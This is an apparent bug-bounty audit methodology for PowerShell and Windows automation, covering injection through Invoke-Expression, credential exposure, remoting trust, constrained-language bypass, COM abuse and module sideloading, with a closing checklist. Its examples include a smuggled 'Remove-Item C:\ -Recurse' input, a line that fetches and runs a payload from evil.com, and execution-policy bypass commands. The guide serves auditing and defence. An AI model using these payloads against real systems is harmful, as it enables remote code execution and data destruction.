# PowerShell / Windows Automation Reference

> Methodology for auditing PowerShell modules, scripts, DSC configurations, and Windows automation.


> **CRITICAL MANDATE: ZERO AI SLOP**
> Do not report generic SAST findings, theoretical missing checks, or low-impact issues (e.g., ReDoS, DoS, resource exhaustion, missing headers, theoretical CSRF). Denial of Service findings are categorically out of scope. Only use this methodology to hunt for **1 solid, unconditionally exploitable, bug-bounty rewardable High/Critical vulnerability**.

---

## Target Profile

- PowerShell modules and scripts
- DSC (Desired State Configuration) resources
- Windows automation frameworks
- PowerShell-based security tools
- Remote management solutions (JEA, PSSession)
- System administration tooling

---

## Primary Vulnerability Classes

### 1. Invocation Abuse

- `Invoke-Expression` with user-controlled strings
- `& $variable` operator with attacker-controlled commands
- `Start-Process` with manipulable arguments
- `Invoke-Command` with injectable script blocks
- `[scriptblock]::Create()` with user input

**Audit pattern:**
```
User input → string interpolation → Invoke-Expression / & operator
Check: Can the input contain PowerShell operators, semicolons, subexpressions?
"$userInput" → "$(malicious-command)" via subexpression expansion
```

### 2. Unsafe Expression Evaluation

- String expansion with `$()` subexpressions containing user data
- `ExpandString()` on user-controlled input
- Format operator `-f` with attacker-controlled format strings
- Dynamic module/script loading from untrusted paths

### 3. Credential Exposure

- Plaintext credentials in scripts, logs, or history
- Credentials in environment variables
- PSCredential objects improperly stored/transmitted
- Credential objects written to transcripts/logs
- SecureString converted back to plaintext insecurely
- DPAPI misuse (wrong scope, portable across machines)

### 4. Remoting Trust Issues

- PSSession to untrusted endpoints (credential relay)
- Insufficient JEA (Just Enough Administration) constraints
- ConstrainedLanguage mode bypass
- Double-hop authentication issues exploited
- WinRM trust configuration (TrustedHosts wildcard)
- NTLM relay through PowerShell remoting

### 5. Execution Policy Assumptions

- Relying on execution policy as security boundary (it is NOT one)
- Bypass via: `powershell -ep bypass`, `Get-Content | iex`, encoded commands
- Module manifest trust assumptions

### 6. COM Object Abuse

- `New-Object -ComObject` with dangerous COM objects (e.g., `Shell.Application`, `WScript.Shell`)
- COM object instantiation from user-controlled CLSIDs
- COM hijacking via registry manipulation

### 7. Module Sideloading

- Module loading from current directory or `$env:PSModulePath` manipulation
- Manifest spoofing (malicious module with trusted name)
- `Import-Module` without path validation
- DLL sideloading via binary modules

---

## PowerShell-Specific Attack Patterns

### Subexpression Injection
```powershell
# Vulnerable:
$name = Read-Host "Enter name"
Invoke-Expression "Get-User -Name $name"
# Attack: user enters: foo; Remove-Item C:\ -Recurse

# Also vulnerable via subexpression:
$msg = "Hello $($userInput)"
# If $userInput = "$(Invoke-WebRequest http://evil.com/payload | iex)"
```

### Constrained Language Mode Bypass
```powershell
# If CLM is enforced, check for:
# - Add-Type with inline C# (sometimes allowed)
# - COM objects that execute code
# - .NET method invocation that's not restricted
# - Module loading from trusted paths
```

### DSC Resource Abuse
```
DSC resource with Script resource:
- SetScript / TestScript / GetScript containing user-influenced values
- Configuration data with injectable values
- Pull server content manipulation
```

---

## Audit Checklist

1. **Search all `Invoke-Expression` / `iex` usage** — is input ever user-controlled?
2. **Search `& $var` patterns** — is the variable attacker-controllable?
3. **Check string expansion** — are user values placed in expandable strings?
4. **Review credential handling** — plaintext? logs? history? transcripts?
5. **Check remoting configuration** — TrustedHosts? JEA constraints? double-hop?
6. **Check module loading** — from current directory? PSModulePath manipulation?
7. **Review COM usage** — dangerous COM objects? User-controlled CLSIDs?
8. **Check execution policy reliance** — is it treated as a security boundary?

---

## Key Questions

1. Can user input reach `Invoke-Expression`, `& operator`, or script block creation?
2. Are credentials properly protected (SecureString, credential manager, not plaintext)?
3. Can PowerShell remoting be abused for lateral movement or privilege escalation?
4. Can constrained language mode be bypassed?
5. Are modules loaded from secure, validated paths?
6. Is the tool vulnerable to PowerShell subexpression injection in strings?
